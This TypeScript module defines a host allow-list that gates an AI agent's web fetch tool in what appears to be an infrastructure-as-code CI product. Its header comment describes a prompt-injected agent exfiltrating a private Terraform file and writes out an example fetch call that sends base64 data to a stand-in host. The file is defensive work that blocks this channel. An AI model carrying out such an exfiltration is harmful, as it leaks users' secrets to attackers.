/**
 * Which hosts the agent's native web fetch may reach.
 *
 * A prompt-injected agent that can read a private file (or a credential) and fetch
 * an arbitrary URL has an exfiltration channel in one request:
 * `WebFetch("https://x.example/?d=<base64 of variables.tf>")`. So the fetch tool is
 * denied unless the URL's host is on an allow-list: the Terraform and OpenTofu
 * registries, the documentation hosts of the clouds and of the scanners whose
 * findings the prompts link to, plus whatever the workflow adds with the
 * `web_fetch_allow` input. The agent's web SEARCH has no host to check, so it is
 * denied outright.
 *
 * The check itself is a plain-JS source string embedded in both gate scripts (the
 * Claude PreToolUse hook and the opencode plugin), the way the write-policy helpers
 * are, so the two runtimes cannot disagree about a URL. It must stay free of
 * backslashes and template placeholders: it is spliced into another template
 * literal.
 */

/**
 * The hosts every run may fetch from. Exact hostnames, or `*.host` for every
 * subdomain of host (not host itself, which is listed separately when wanted).
 *
 *  - registries: Terraform and OpenTofu provider, module and resource docs.
 *  - cloud docs: the provider documentation the prompts point the agent to.
 *  - scanner docs: the rule pages Trivy and Checkov link from a finding.
 *  - the product's own docs, which the engine prints into logs and comments.
 *
 * Deliberately absent: github.com and the raw-content hosts, which accept
 * attacker-controlled writes (an issue comment, a gist) and so double as an
 * exfiltration sink. A workflow that wants them adds them.
 */
export const DEFAULT_WEB_FETCH_HOSTS: readonly string[] = [
  "registry.terraform.io",
  "developer.hashicorp.com",
  "registry.opentofu.org",
  "search.opentofu.org",
  "opentofu.org",
  "terratest.gruntwork.io",
  "docs.aws.amazon.com",
  "learn.microsoft.com",
  "cloud.google.com",
  "avd.aquasec.com",
  "docs.prismacloud.io",
  "infraweaver.io",
];

/** A host entry: a bare hostname, `*.hostname`, or the single `*` that opens every host. */
const HOST_ENTRY = /^(\*|(\*\.)?[a-z0-9]([a-z0-9-]*[a-z0-9])?(\.[a-z0-9]([a-z0-9-]*[a-z0-9])?)+)$/;

export type WebFetchAllow = {
  /** the defaults plus the valid extras, de-duplicated, in a stable order. */
  hosts: string[];
  /** entries that were not a hostname, as the workflow wrote them. */
  ignored: string[];
};

/**
 * Parse the `web_fetch_allow` input (comma- or newline-separated) on top of the
 * defaults. An entry may carry a scheme, a port or a path, which are dropped:
 * the list is of hosts, and a URL pasted from a browser should still work.
 * `*` lifts the restriction entirely; the caller says so in the log.
 */
export function resolveWebFetchAllow(raw: string | undefined): WebFetchAllow {
  const hosts = [...DEFAULT_WEB_FETCH_HOSTS];
  const ignored: string[] = [];
  for (const piece of (raw ?? "").split(/[\n,]/)) {
    const written = piece.trim();
    if (!written) continue;
    const entry = written
      .toLowerCase()
      .replace(/^[a-z][a-z0-9+.-]*:\/\//, "")
      .replace(/[/?#].*$/, "")
      .replace(/:\d+$/, "");
    if (!HOST_ENTRY.test(entry)) {
      ignored.push(written);
      continue;
    }
    if (!hosts.includes(entry)) hosts.push(entry);
  }
  return { hosts, ignored };
}

/** true when the allow-list lifts the restriction (the `*` entry). */
export function webFetchIsOpen(hosts: readonly string[]): boolean {
  return hosts.includes("*");
}

/**
 * The URL check, as source for the gate scripts. Defines:
 *
 *  - `webFetchRefusal(rawUrl, allowedHosts)`: `null` when the fetch may go ahead,
 *    else `{ host, message }`, where `host` is what to log (empty when the URL
 *    had no usable host) and `message` is what the agent is told.
 *
 * Refuses a URL that does not parse, is not http(s), carries credentials, or whose
 * host is not on the list. Hosts compare lower-case with a trailing dot removed.
 */
export const WEB_FETCH_GATE_HELPERS_SOURCE = `
function webFetchHostOf(rawUrl) {
  let parsed;
  try {
    parsed = new URL(String(rawUrl));
  } catch (err) {
    return null;
  }
  if (parsed.protocol !== "https:" && parsed.protocol !== "http:") return null;
  if (parsed.username || parsed.password) return null;
  const host = parsed.hostname.toLowerCase();
  return host.endsWith(".") ? host.slice(0, -1) : host;
}

function webFetchHostAllowed(host, allowedHosts) {
  for (const entry of allowedHosts) {
    if (entry === "*") return true;
    if (entry.startsWith("*.")) {
      if (host.endsWith(entry.slice(1))) return true;
    } else if (host === entry) {
      return true;
    }
  }
  return false;
}

function webFetchRefusal(rawUrl, allowedHosts) {
  const host = webFetchHostOf(rawUrl);
  if (host === null) {
    return {
      host: "",
      message:
        "web fetch refused: the URL is not a plain http(s) URL with a host (no credentials in it). " +
        "fetch documentation from an allowed host instead.",
    };
  }
  if (webFetchHostAllowed(host, allowedHosts)) return null;
  return {
    host,
    message:
      "web fetch refused: '" + host + "' is not on this run's allow-list. " +
      "documentation hosts such as the Terraform registry are allowed; anything else is not. " +
      "work from the repository and the tools' own output instead.",
  };
}
`;
